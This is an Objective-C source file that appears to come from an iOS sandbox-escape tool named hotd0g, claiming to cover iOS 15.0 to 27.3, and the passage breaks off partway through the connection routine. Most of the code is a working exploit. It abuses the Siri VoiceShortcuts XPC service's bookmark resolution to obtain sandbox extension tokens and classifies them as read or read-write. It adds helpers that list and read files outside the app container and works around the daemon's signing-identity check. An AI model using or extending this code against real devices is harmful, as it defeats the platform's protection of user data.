//
//  Hotd0gShim.m
//  hotd0g
//
//  Created by Simon Münch on 7/24/26.
//

/*
     hotd0g - A sandbox escape for iOS 15.0 - 27.3 (RC).
     Copyright (C) 2026 Simon Münch (lostfnm)

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     You should have received a copy of the GNU General Public License
     along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

#import "Hotd0gShim.h"
#import <FileProvider/FileProvider.h>
#import <CoreFoundation/CoreFoundation.h>
#import <dlfcn.h>
#import <dirent.h>
#import <sys/stat.h>
#import <unistd.h>
#import <errno.h>
#import <fcntl.h>
#import <sys/utsname.h>
#import <sys/sysctl.h>
#include <limits.h>
#include <stdint.h>

extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

@class FPSandboxingURLWrapper;

/// resolveBookmarkData: replies with THREE args (wrapper, bookmark, error). Matching the
/// exact signature matters — a bare (id) reply yields a misleading 4097/INTERRUPTED error.
@protocol HDVoiceShortcuts <NSObject>
- (void)getVoiceShortcutsWithCompletion:(void (^)(NSArray *shortcuts, NSError *error))completion;
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error))completion;
@end

/// NSXPCInterface exposes the class-whitelist accessors through a private
/// interface on iOS; declare just the two calls the probe needs.
@protocol HDXPCInterface <NSObject>
- (NSSet *)classesForSelector:(SEL)selector argumentIndex:(NSUInteger)argumentIndex ofReply:(BOOL)ofReply;
- (void)setClasses:(NSSet *)classes forSelector:(SEL)selector argumentIndex:(NSUInteger)argumentIndex ofReply:(BOOL)ofReply;
@end

@protocol HDFileProviderDaemon <NSObject>
- (void)getDomainsForProviderIdentifier:(NSString *)provider
                      completionHandler:(void (^)(NSString *providerIdentifier, NSArray *domains, NSError *error))completion;
- (void)addDomain:(id)domain forProviderIdentifier:(NSString *)provider
        byImportingDirectoryAtURL:(NSURL *)url nonWrappedURL:(NSURL *)nonWrappedURL
        userAllowedDBDrop:(BOOL)allowed knownFolders:(NSArray *)knownFolders
        completionHandler:(void (^)(NSString *domainIdentifier, NSError *error))completion;
- (void)removeDomain:(id)domain completionHandler:(void (^)(NSError *error))completion;
- (void)extendSandboxForFileURL:(NSURL *)url fromProviderID:(NSString *)provider
    toConsumerID:(NSString *)consumer completionHandler:(void (^)(FPSandboxingURLWrapper *wrapper, NSError *error))completion;
- (void)extendBookmarkForFileURL:(NSURL *)url toConsumerID:(NSString *)consumer
    options:(NSUInteger)options completionHandler:(void (^)(NSData *bookmark, NSError *error))completion;
- (void)extendBookmarkForItemID:(id)itemID consumerID:(NSString *)consumer
    completionHandler:(void (^)(NSString *bookmarkableString, NSError *error))completion;
- (void)documentURLFromItemID:(id)itemID creatingPlaceholderIfMissing:(BOOL)create
    ignoreAlternateContentsURL:(BOOL)ignore
    completionHandler:(void (^)(FPSandboxingURLWrapper *wrapper, FPSandboxingURLWrapper *alternate, NSError *error))completion;
@end

#pragma mark - logging

static void (^gLog)(NSString *) = nil;
static id gConn = nil;
static id<HDVoiceShortcuts> gProxy = nil;
// Set by the XPC handlers. A dead connection must never be reused: otherwise
// every later grant talks to an invalidated proxy and the only fix is a relaunch.
// The generation counter makes a late invalidation callback from an old
// connection harmless; it must not mark the replacement connection as dead.
static volatile BOOL gConnectionDead = NO;
static volatile int gConnectionGeneration = 0;
// Generation of the proxy currently published in gProxy. A timeout is only
// allowed to kill the connection it was actually talking to; a late timeout
// from a retired connection must not invalidate its replacement.
static volatile int gProxyGeneration = 0;
// Invalidated connections are kept alive until the process exits. Releasing one
// while another thread is still inside a proxy call was the original crash.
// Do not trim this array: an eviction is exactly the use-after-free the
// retirement list exists to prevent.
static NSMutableArray *gRetiredConnections = nil;

// VoiceShortcuts may not be launched yet on a cold boot or may be restarting
// after a jetsam. The connection probe retries the complete handshake (new
// connection, new generation) with a short backoff. The probe resolves a
// bookmark in the app's own folder, which is much cheaper than enumerating the
// Shortcuts database. The last attempt also rebuilds the interface from the
// local protocol declaration in case the private framework is unavailable.
static const int kHDConnectMaxAttempts = 3;
static const NSTimeInterval kHDConnectControlTimeouts[] = { 5.0, 8.0, 8.0 };
static const useconds_t kHDConnectRetryDelayMs[] = { 250, 750 };

// hd_read never allocates more than this per call. The caller can ask for a
// larger chunk; it is clamped and the reply says so with `capped`.
static const unsigned long long kHDReadHardCap = 32ULL * 1024ULL * 1024ULL;

static NSData *gCarrierOverride = nil;
static NSData *gCarrierBookmark = nil;
static NSString *gCarrierBlob = nil;
static NSString *gCarrierDomain = nil;
static BOOL gCarrierIsReal = NO;

static NSLock *CarrierLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

void hd_set_carrier_bookmark(NSData *bookmark) {
    NSLock *lock = CarrierLock();
    [lock lock];
    gCarrierOverride = [bookmark copy];
    gCarrierBookmark = nil;
    gCarrierBlob = nil;
    gCarrierDomain = nil;
    gCarrierIsReal = NO;
    [lock unlock];
}

void hd_set_logger(void (^log)(NSString *line)) { gLog = [log copy]; }

static void L(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    fprintf(stdout, "[hotd0g] %s\n", line.UTF8String ?: "(null)");
    fflush(stdout);
    NSLog(@"[hotd0g] %@", line);
    if (gLog) gLog(line);
}

/// 4097/4099 are NSXPCConnectionInterrupted/Invalid. They mean the transport
/// is gone, not that the daemon denied the operation, so the caller must have
/// hd_connect build a new connection before it interprets any failure.
static BOOL HDFatalXPCError(NSError *error) {
    if (!error) return NO;
    return [error.domain isEqualToString:NSCocoaErrorDomain] &&
           (error.code == 4097 || error.code == 4099);
}

static NSString *NormalizedPrivatePath(NSString *path) {
    return [path hasPrefix:@"/var/"] ? [@"/private" stringByAppendingString:path] : (path ?: @"");
}

#pragma mark - read-only filesystem primitives

static NSString *ModeString(mode_t m) {
    char s[11];
    switch (m & S_IFMT) {
        case S_IFDIR:  s[0] = 'd'; break;
        case S_IFLNK:  s[0] = 'l'; break;
        case S_IFREG:  s[0] = '-'; break;
        case S_IFSOCK: s[0] = 's'; break;
        case S_IFIFO:  s[0] = 'p'; break;
        case S_IFCHR:  s[0] = 'c'; break;
        case S_IFBLK:  s[0] = 'b'; break;
        default:       s[0] = '?'; break;
    }
    const char *rwx = "rwxrwxrwx";
    for (int i = 0; i < 9; i++) s[i + 1] = (m & (1 << (8 - i))) ? rwx[i] : '-';
    if (m & S_ISUID) s[3] = (m & S_IXUSR) ? 's' : 'S';
    if (m & S_ISGID) s[6] = (m & S_IXGRP) ? 's' : 'S';
    if (m & S_ISVTX) s[9] = (m & S_IXOTH) ? 't' : 'T';
    s[10] = 0;
    return @(s);
}

/// Counts entries without keeping them. -1 means opendir failed; errno is left set.
static int CountEntries(const char *p) {
    DIR *d = opendir(p);
    if (!d) return -1;
    int n = 0;
    struct dirent *e;
    while ((e = readdir(d))) {
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        n++;
    }
    closedir(d);
    return n;
}

/// Used by hd_status; `count` adds the opendir walk.
static NSDictionary *StatusCommon(NSString *path, BOOL count) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return @{ @"exists": @NO, @"errnoValue": @(EINVAL), @"isDir": @NO,
                      @"readable": @NO, @"writable": @NO, @"listable": @NO,
                      @"entryCount": @(-1) };
    struct stat st;
    BOOL exists = (lstat(p, &st) == 0);
    int le = exists ? 0 : errno;
    BOOL isDir = NO;
    if (exists) {
        isDir = S_ISDIR(st.st_mode);
        if (S_ISLNK(st.st_mode)) {
            struct stat ts;
            if (stat(p, &ts) == 0) isDir = S_ISDIR(ts.st_mode);
        }
    }
    BOOL readable = (access(p, R_OK) == 0);
    BOOL writable = (access(p, W_OK) == 0);   // permission query only; writes nothing
    // A fast status must not walk a directory that can contain thousands of
    // containers. Opening and closing it proves listability in O(1); the full
    // entry count is only computed when the caller explicitly asks for it.
    BOOL listable = NO;
    int n = -1;
    if (isDir) {
        DIR *d = opendir(p);
        if (d) {
            listable = YES;
            closedir(d);
            if (count) n = CountEntries(p);
        }
    }
    return @{ @"exists": @(exists), @"errnoValue": @(le), @"isDir": @(isDir),
              @"readable": @(readable), @"writable": @(writable),
              @"listable": @(listable),
              @"entryCount": @(n),
              @"size": @(exists ? (unsigned long long)st.st_size : 0),
              @"modeString": exists ? ModeString(st.st_mode) : @"?????????",
              @"uid": @(exists ? st.st_uid : 0),
              @"gid": @(exists ? st.st_gid : 0),
              @"mtime": @(exists ? (double)st.st_mtimespec.tv_sec : 0) };
}

NSDictionary *hd_status(NSString *path) { return StatusCommon(path, YES); }

NSDictionary *hd_list(NSString *path) {
    const char *p = path.fileSystemRepresentation;
    DIR *d = p ? opendir(p) : NULL;
    if (!d) {
        int e = p ? errno : EINVAL;
        return @{ @"ok": @NO, @"errnoValue": @(e), @"entries": @[] };
    }
    NSMutableArray *out = [NSMutableArray array];
    struct dirent *e;
    int readError = 0;
    NSUInteger skippedNames = 0;
    for (;;) {
        errno = 0;
        e = readdir(d);
        if (!e) {
            readError = errno;
            break;
        }
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        NSString *name = @(e->d_name);
        if (!name) {
            skippedNames++;
            continue;
        }
        NSString *full = [path isEqualToString:@"/"]
            ? [@"/" stringByAppendingString:name]
            : [path stringByAppendingPathComponent:name];
        const char *fp = full.fileSystemRepresentation;

        struct stat st;
        BOOL haveStat = (fp && lstat(fp, &st) == 0);
        BOOL isLink = haveStat && S_ISLNK(st.st_mode);
        BOOL isDir  = haveStat && S_ISDIR(st.st_mode);
        NSString *linkTarget = nil;
        BOOL linkIsDir = NO;
        if (isLink) {
            char buf[PATH_MAX];
            ssize_t n = readlink(fp, buf, sizeof(buf) - 1);
            if (n > 0) { buf[n] = 0; linkTarget = @(buf); }
            struct stat ts;
            if (stat(fp, &ts) == 0) linkIsDir = S_ISDIR(ts.st_mode);
        }
        [out addObject:@{
            @"name": name,
            @"path": full,
            @"isDir": @(isDir),
            @"isLink": @(isLink),
            @"linkTarget": linkTarget ?: @"",
            @"linkIsDir": @(linkIsDir),
            @"size": @(haveStat ? (unsigned long long)st.st_size : 0),
            @"mode": @(haveStat ? st.st_mode : 0),
            @"modeString": haveStat ? ModeString(st.st_mode) : @"?????????",
            @"uid": @(haveStat ? st.st_uid : 0),
            @"gid": @(haveStat ? st.st_gid : 0),
            @"mtime": @(haveStat ? (double)st.st_mtimespec.tv_sec : 0),
            @"readable": @(fp && access(fp, R_OK) == 0),
            @"writable": @(fp && access(fp, W_OK) == 0),
            @"statted": @(haveStat),
        }];
    }
    closedir(d);
    if (readError)
        return @{ @"ok": @NO, @"complete": @NO, @"errnoValue": @(readError),
                  @"skippedNames": @(skippedNames), @"entries": out };
    [out sortUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
        BOOL da = [a[@"isDir"] boolValue] || [a[@"linkIsDir"] boolValue];
        BOOL db = [b[@"isDir"] boolValue] || [b[@"linkIsDir"] boolValue];
        if (da != db) return da ? NSOrderedAscending : NSOrderedDescending;
        return [a[@"name"] localizedStandardCompare:b[@"name"]];
    }];
    return @{ @"ok": @YES, @"complete": @(skippedNames == 0),
              @"skippedNames": @(skippedNames), @"errnoValue": @0, @"entries": out };
}

NSDictionary *hd_read(NSString *path, unsigned long long offset, unsigned long long maxBytes) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return @{ @"ok": @NO, @"errnoValue": @(EINVAL), @"size": @0 };
    if (maxBytes == 0)
        return @{ @"ok": @NO, @"errnoValue": @(EINVAL), @"size": @0,
                  @"error": @"maxBytes must be greater than zero" };
    if (offset > (unsigned long long)INT64_MAX)
        return @{ @"ok": @NO, @"errnoValue": @(EOVERFLOW), @"size": @0 };

    int fd = open(p, O_RDONLY | O_CLOEXEC);
    if (fd < 0) return @{ @"ok": @NO, @"errnoValue": @(errno), @"size": @0 };
    struct stat st;
    if (fstat(fd, &st) != 0) {
        int e = errno; close(fd);
        return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @0 };
    }
    if (!S_ISREG(st.st_mode)) {
        int e = S_ISDIR(st.st_mode) ? EISDIR : EINVAL;
        close(fd);
        return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @0,
                  @"error": @"not a regular file" };
    }

    unsigned long long size = st.st_size > 0 ? (unsigned long long)st.st_size : 0;
    if (offset > size) offset = size;
    unsigned long long requested = maxBytes;
    if (maxBytes > kHDReadHardCap) maxBytes = kHDReadHardCap;
    unsigned long long remaining = size - offset;
    if (maxBytes > remaining) maxBytes = remaining;
    NSUInteger want = (NSUInteger)maxBytes;

    NSMutableData *buf = [NSMutableData dataWithLength:want];
    if (!buf) {
        close(fd);
        return @{ @"ok": @NO, @"errnoValue": @(ENOMEM), @"size": @(size) };
    }
    NSUInteger total = 0;
    int readError = 0;
    while (total < want) {
        ssize_t got = pread(fd, (uint8_t *)buf.mutableBytes + total,
                            (size_t)(want - total),
                            (off_t)(offset + (unsigned long long)total));
        if (got < 0) {
            if (errno == EINTR) continue;
            readError = errno;
            break;
        }
        if (got == 0) break;
        total += (NSUInteger)got;
    }
    close(fd);
    if (readError) {
        return @{ @"ok": @NO, @"errnoValue": @(readError), @"size": @(size),
                  @"requestedBytes": @(requested), @"bytesRead": @(total) };
    }
    [buf setLength:total];
    unsigned long long nextOffset = offset + (unsigned long long)total;
    return @{ @"ok": @YES, @"errnoValue": @0, @"size": @(size),
              @"offset": @(offset), @"requestedBytes": @(requested),
              @"bytesRead": @(total), @"nextOffset": @(nextOffset),
              @"hasMore": @(nextOffset < size),
              @"capped": @(requested > kHDReadHardCap),
              @"data": buf };
}

#pragma mark - the bug

static NSString *TokenPreview(NSData *token) {
    NSMutableString *s = [NSMutableString string];
    const unsigned char *b = token.bytes;
    for (NSUInteger i = 0; i < MIN(token.length, (NSUInteger)320); i++) {
        if (b[i] >= 0x20 && b[i] < 0x7f) [s appendFormat:@"%c", b[i]];
        else [s appendFormat:@"\\x%02x", b[i]];
    }
    return s;
}

/// Reads the issued extension class straight out of the token. read-write is
/// checked FIRST because "read" is a prefix of "read-write".
static NSString *TokenClass(NSData *token) {
    NSString *s = [[NSString alloc] initWithData:token encoding:NSASCIIStringEncoding];
    if (!s) {
        NSMutableString *m = [NSMutableString string];
        const unsigned char *b = token.bytes;
        for (NSUInteger i = 0; i < token.length; i++)
            [m appendFormat:@"%c", (b[i] >= 0x20 && b[i] < 0x7f) ? b[i] : '.'];
        s = m;
    }
    if ([s containsString:@"com.apple.app-sandbox.read-write"]) return @"read-write";
    if ([s containsString:@"com.apple.app-sandbox.read"])       return @"read";
    if ([s containsString:@"com.apple.security.exception"])      return @"exception";
    return @"unknown";
}

static void LoadFrameworks(void) {
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (int i = 0; i < 5; i++) {
        void *h = dlopen(paths[i], RTLD_NOW);
        L(@"dlopen %s -> %s", strrchr(paths[i], '/') + 1, h ? "ok" : dlerror());
    }
}

#pragma mark - signing identity

// siriactionsd identifies a client by the bundle id inside the signature:
// application-identifier with the team prefix removed, or the code-signing
// identifier. If that id does not match the installed app's bundle id, the
// daemon cuts the connection before it processes any call. Read the values
// through dlsym so the build does not depend on private Security headers.
typedef struct __SecTask *HDSecTaskRef;
typedef HDSecTaskRef (*HDSecTaskCreateFromSelfFn)(CFAllocatorRef);
typedef CFTypeRef (*HDSecTaskCopyEntitlementFn)(HDSecTaskRef, CFStringRef, CFErrorRef *);
typedef CFStringRef (*HDSecTaskCopySigningIdentifierFn)(HDSecTaskRef, CFErrorRef *);

static HDSecTaskCreateFromSelfFn gSecTaskCreateFromSelf = NULL;
static HDSecTaskCopyEntitlementFn gSecTaskCopyEntitlement = NULL;
static HDSecTaskCopySigningIdentifierFn gSecTaskCopySigningIdentifier = NULL;

static void HDLoadSecuritySymbols(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        void *handle = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY);
        void *scope = handle ?: RTLD_DEFAULT;
        gSecTaskCreateFromSelf = (HDSecTaskCreateFromSelfFn)dlsym(scope, "SecTaskCreateFromSelf");
        gSecTaskCopyEntitlement = (HDSecTaskCopyEntitlementFn)dlsym(scope, "SecTaskCopyValueForEntitlement");
        gSecTaskCopySigningIdentifier = (HDSecTaskCopySigningIdentifierFn)dlsym(scope, "SecTaskCopySigningIdentifier");
    });
}

static NSString *HDCopyCFString(CFTypeRef value) {
    if (!value) return nil;
    if (CFGetTypeID(value) == CFStringGetTypeID()) return CFBridgingRelease(value);
    CFRelease(value);
    return nil;
}

/// The bundle id siriactionsd derives from a signature.
static NSString *HDClientBundleID(NSString *applicationIdentifier, NSString *signingIdentifier) {
    if (applicationIdentifier.length) {
        NSRange dot = [applicationIdentifier rangeOfString:@"."];
        if (dot.location == NSNotFound) return applicationIdentifier;
        NSString *bundle = [applicationIdentifier substringFromIndex:NSMaxRange(dot)];
        return bundle.length ? bundle : nil;
    }
    return signingIdentifier.length ? signingIdentifier : nil;
}

static BOOL HDLooksLikeSignulous(NSString *bundleID) {
    static NSRegularExpression *pattern;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        pattern = [NSRegularExpression regularExpressionWithPattern:@"^app\\.[a-z]+[0-9]+\\.[a-z]+[0-9]+$"
                                                            options:0 error:nil];
    });
    if (!bundleID.length || !pattern) return NO;
    return [pattern firstMatchInString:bundleID options:0 range:NSMakeRange(0, bundleID.length)] != nil;
}

/// nil when the signature names the installed bundle, otherwise an actionable
/// explanation for the connection failure.
static NSString *HDSigningIdentityProblem(void) {
    HDLoadSecuritySymbols();
    if (!gSecTaskCreateFromSelf) return nil;

    HDSecTaskRef task = gSecTaskCreateFromSelf(kCFAllocatorDefault);
    if (!task) return nil;
    NSString *applicationIdentifier = gSecTaskCopyEntitlement
        ? HDCopyCFString(gSecTaskCopyEntitlement(task, CFSTR("application-identifier"), NULL))
        : nil;
    NSString *signingIdentifier = gSecTaskCopySigningIdentifier
        ? HDCopyCFString(gSecTaskCopySigningIdentifier(task, NULL))
        : nil;
    CFRelease(task);

    NSString *seen = HDClientBundleID(applicationIdentifier, signingIdentifier);
    NSString *installed = [NSBundle mainBundle].bundleIdentifier ?: @"";
    if (!seen.length) {
        return @"the signature has neither an application-identifier nor a signing identifier";
    }
    if (!installed.length || [seen isEqualToString:installed]) return nil;

    if (HDLooksLikeSignulous(seen)) {
        return [NSString stringWithFormat:
            @"the Siri Shortcuts service identifies this app as \"%@\" but it is installed as \"%@\"; "
             "re-sign with Match provisioning identifier turned on",
            seen, installed];
    }
    return [NSString stringWithFormat:
        @"the Siri Shortcuts service identifies this app as \"%@\" but it is installed as \"%@\"; "
         "re-sign so application-identifier matches the bundle id",
        seen, installed];
}

#pragma mark - XPC connection

static NSData *HDSelfBookmark(NSString **outError) {
    NSString *directory = NSTemporaryDirectory();
    if (!directory.length) directory = NSHomeDirectory();
    if (!directory.length) {
        if (outError) *outError = @"could not locate the app container for a probe bookmark";
        return nil;
    }
    NSError *error = nil;
    NSData *bookmark = [[NSURL fileURLWithPath:directory]
        bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil
                   relativeToURL:nil error:&error];
    if (!bookmark.length) {
        if (outError) {
            *outError = [NSString stringWithFormat:
                @"could not build a probe bookmark for %@: %@ %ld",
                directory, error.domain ?: @"NSError", (long)error.code];
        }
        return nil;
    }
    return bookmark;
}

static void HDAllowWrapperClass(NSXPCInterface *interface) {
    Class wrapper = NSClassFromString(@"FPSandboxingURLWrapper");
    if (!wrapper || !interface) return;
    id<HDXPCInterface> api = (id<HDXPCInterface>)interface;
    SEL selector = @selector(resolveBookmarkData:completion:);
    @try {
        NSSet *existing = [api classesForSelector:selector argumentIndex:0 ofReply:YES];
        NSMutableSet *allowed = existing ? [existing mutableCopy] : [NSMutableSet set];
        [allowed addObject:wrapper];
        [api setClasses:allowed forSelector:selector argumentIndex:0 ofReply:YES];
    } @catch (NSException *exception) {
        L(@"interface class setup failed: %@", exception.reason ?: exception.name);
    }
}

static NSLock *ConnectLock(void) {
    static NSLock *l;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ l = [NSLock new]; });
    return l;
}

/// Return a retained reference to the current proxy and its generation.
/// Holding the lock only for the pointer read keeps callers from racing
/// hd_connect, and the strong local keeps the proxy alive even if another
/// thread replaces the connection while an XPC reply is in flight.
static id<HDVoiceShortcuts> HDRetainProxyGeneration(int *outGeneration) {
    NSLock *lock = ConnectLock();
    [lock lock];
    id<HDVoiceShortcuts> proxy = gProxy;
    if (outGeneration) *outGeneration = gProxyGeneration;
    [lock unlock];
    return proxy;
}

static BOOL HDConnectionIsUsable(void) {
    NSLock *lock = ConnectLock();
    [lock lock];
    BOOL usable = gProxy != nil && !gConnectionDead &&
                  gProxyGeneration == gConnectionGeneration;
    [lock unlock];
    return usable;
}

/// Keep a connection alive for the lifetime of the process. An in-flight proxy
/// call can outlive the attempt that started it; releasing the transport on a
/// timeout is exactly the use-after-free this list prevents.
static void HDRetireConnectionLocked(id connection) {
    if (!connection) return;
    if (!gRetiredConnections) gRetiredConnections = [NSMutableArray array];
    [gRetiredConnections addObject:connection];
}

/// Move the current connection to the retirement list and neutralize its
/// generation. The caller must hold ConnectLock.
static void HDRetireCurrentConnectionLocked(void) {
    HDRetireConnectionLocked(gConn);
    gProxy = nil;
    gConn = nil;
    gConnectionDead = NO;
    gProxyGeneration = 0;
    gConnectionGeneration++;
}

/// Mark only the connection the failing call actually used. A late timeout
/// from an old proxy must never kill the replacement built by another thread.
static void HDMarkConnectionDeadForGeneration(int generation) {
    if (generation <= 0) return;
    NSLock *lock = ConnectLock();
    [lock lock];
    BOOL marked = (generation == gProxyGeneration && generation == gConnectionGeneration);
    if (marked) gConnectionDead = YES;
    [lock unlock];
    if (marked) L(@"xpc: generation %d marked dead; the next call will reconnect", generation);
}

/// Open one connection and prove the daemon processes a call. The probe is
/// resolveBookmarkData: on the app's own temporary folder, not
/// getVoiceShortcutsWithCompletion:. The latter enumerates the Shortcuts
/// database and can block for many seconds on a cold or busy daemon even
/// though the resolver used by the exploit is ready. Any completion reply,
/// including a normal NSError, proves the connection is alive.
static BOOL HDProbeConnection(BOOL useLocalProtocol, NSData *bookmark, int generation,
                              NSTimeInterval timeout, id *outConnection,
                              id<HDVoiceShortcuts> *outProxy, NSString **outControl,
                              NSString **outError, BOOL *outProtocolReal) {
    Class connClass = NSClassFromString(@"NSXPCConnection");
    if (!connClass) {
        if (outError) *outError = @"NSXPCConnection absent";
        return NO;
    }

    id connection = [[connClass alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:")
                                            withObject:@"com.apple.siri.VoiceShortcuts.xpc"
                                            withObject:nil];
    if (!connection) {
        if (outError) *outError = @"could not create NSXPCConnection";
        return NO;
    }
    // Publish the transport before the probe can fail so the caller can keep
    // an invalidated connection alive until process exit.
    if (outConnection) *outConnection = connection;

    // Prefer the daemon's real protocol so the wire signature cannot be ours
    // to get wrong. The local declaration is the documented fallback when the
    // framework is missing or its protocol has a different reply shape.
    Protocol *real = useLocalProtocol ? nil : NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    if (outProtocolReal) *outProtocolReal = (real != nil);
    NSXPCInterface *iface = real
        ? [NSXPCInterface interfaceWithProtocol:real]
        : [NSXPCInterface interfaceWithProtocol:@protocol(HDVoiceShortcuts)];
    if (!real) HDAllowWrapperClass(iface);
    L(real ? @"interface built from REAL VCVoiceShortcutManagerXPCInterface"
           : @"WARNING: using local VoiceShortcuts declaration");
    [connection setRemoteObjectInterface:iface];

    [connection setInterruptionHandler:^{
        if (generation == gConnectionGeneration) gConnectionDead = YES;
        L(@"!! INTERRUPTED (generation %d)", generation);
    }];
    [connection setInvalidationHandler:^{
        if (generation == gConnectionGeneration) gConnectionDead = YES;
        L(@"!! INVALIDATED (generation %d)", generation);
    }];
    [connection resume];
    L(@"xpc_connect com.apple.siri.VoiceShortcuts.xpc -> resumed (generation %d, probe %.1fs)",
      generation, timeout);

    dispatch_semaphore_t semaphore = dispatch_semaphore_create(0);
    __block BOOL replied = NO;
    __block NSError *proxyError = nil;
    __block NSString *control = nil;
    id<HDVoiceShortcuts> proxy = [connection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        if (!proxyError) proxyError = error;
        // This handler is stored with the proxy, so it must also mark later
        // transport failures dead, not only the probe's own error.
        if (generation == gConnectionGeneration) gConnectionDead = YES;
        L(@"proxy error (generation %d): %@ %ld",
          generation, error.domain, (long)error.code);
        dispatch_semaphore_signal(semaphore);
    }];
    @try {
        [proxy resolveBookmarkData:bookmark completion:^(FPSandboxingURLWrapper *wrapper,
                                                          NSData *resolvedBookmark,
                                                          NSError *error) {
            replied = YES;
            if (error) {
                if (!proxyError) proxyError = error;
                control = [NSString stringWithFormat:@"self bookmark reply: %@ %ld",
                           error.domain, (long)error.code];
            } else if (wrapper) {
                control = @"self bookmark resolved";
            } else {
                control = @"self bookmark replied";
            }
            dispatch_semaphore_signal(semaphore);
        }];
    } @catch (NSException *exception) {
        if (outError) {
            *outError = [NSString stringWithFormat:@"resolveBookmarkData raised: %@",
                         exception.reason ?: exception.name];
        }
        [connection invalidate];
        return NO;
    }

    BOOL timedOut = dispatch_semaphore_wait(semaphore,
        dispatch_time(DISPATCH_TIME_NOW, (int64_t)(timeout * NSEC_PER_SEC))) != 0;
    BOOL transportFailed = HDFatalXPCError(proxyError);
    if (timedOut) {
        if (outError) {
            *outError = [NSString stringWithFormat:
                @"self bookmark probe did not reply within %.1fs", timeout];
        }
        [connection invalidate];
        return NO;
    }
    if (!replied || transportFailed) {
        if (outError) {
            *outError = proxyError
                ? [NSString stringWithFormat:@"probe transport failed: %@ %ld",
                   proxyError.domain, (long)proxyError.code]
                : @"self bookmark probe did not reply";
        }
        [connection invalidate];
        return NO;
    }

    if (outConnection) *outConnection = connection;
    if (outProxy) *outProxy = proxy;
    if (outControl) *outControl = control ?: @"self bookmark replied";
    return YES;
}

NSDictionary *hd_connect(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    NSLock *lock = ConnectLock();
    [lock lock];
    // Already connected: hand back the live proxy instead of building a second
    // connection over the globals the first proxy still points at. Two concurrent
    // connects previously released gConn underneath an in-flight proxy and trapped.
    if (gProxy && gConn && !gConnectionDead &&
        gProxyGeneration == gConnectionGeneration) {
        [lock unlock];
        L(@"hd_connect: reusing the live connection");
        return @{ @"ok": @YES,
                  @"protocolReal": @(NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface") != nil),
                  @"control": @"reused", @"shortcutCount": @(-1),
                  @"attempts": @0, @"recovered": @NO };
    }
    if (gProxy || gConn || gConnectionDead) {
        L(@"hd_connect: retiring the previous connection (dead=%@)",
          gConnectionDead ? @"yes" : @"no");
        HDRetireCurrentConnectionLocked();
    }

    LoadFrameworks();
    NSString *bookmarkError = nil;
    NSData *probeBookmark = HDSelfBookmark(&bookmarkError);
    if (!probeBookmark.length) {
        [lock unlock];
        return @{ @"ok": @NO, @"protocolReal": @NO, @"control": @"failed",
                  @"attempts": @0, @"error": bookmarkError ?: @"self bookmark failed" };
    }

    BOOL protocolReal = NO;
    NSString *lastError = @"no connect attempt";
    for (int attempt = 1; attempt <= kHDConnectMaxAttempts; attempt++) {
        if (attempt > 1) {
            useconds_t delayMs = kHDConnectRetryDelayMs[MIN(attempt - 2, 1)];
            L(@"hd_connect: retry %d/%d after %u ms",
              attempt, kHDConnectMaxAttempts, (unsigned)delayMs);
            usleep(delayMs * 1000);
        }
        @autoreleasepool {
            int generation = ++gConnectionGeneration;
            NSTimeInterval timeout =
                kHDConnectControlTimeouts[MIN(attempt - 1, kHDConnectMaxAttempts - 1)];
            id connection = nil;
            id<HDVoiceShortcuts> proxy = nil;
            NSString *control = nil;
            NSString *probeError = nil;
            BOOL attemptProtocolReal = NO;
            // The local declaration is the last-resort fallback. The real
            // protocol is preferred on the first two attempts.
            BOOL useLocal = (attempt == kHDConnectMaxAttempts);
            BOOL ok = HDProbeConnection(useLocal, probeBookmark, generation, timeout,
                                        &connection, &proxy, &control,
                                        &probeError, &attemptProtocolReal);
            protocolReal = attemptProtocolReal;
            BOOL invalidated = gConnectionDead || generation != gConnectionGeneration;
            if (ok && !invalidated) {
                gConn = connection;
                gProxy = proxy;
                gProxyGeneration = generation;
                L(@"CONTROL self bookmark -> %@ (attempt %d/%d)",
                  control, attempt, kHDConnectMaxAttempts);
                [lock unlock];
                return @{ @"ok": @YES, @"protocolReal": @(protocolReal),
                          @"control": control ?: @"self bookmark replied",
                          @"shortcutCount": @(-1),
                          @"attempts": @(attempt), @"recovered": @(attempt > 1) };
            }

            if (invalidated) {
                lastError = probeError.length
                    ? [NSString stringWithFormat:@"connection invalidated during self bookmark probe (%@)", probeError]
                    : @"connection invalidated during self bookmark probe";
            } else if (probeError.length) {
                lastError = probeError;
            } else {
                lastError = @"self bookmark probe did not reply";
            }
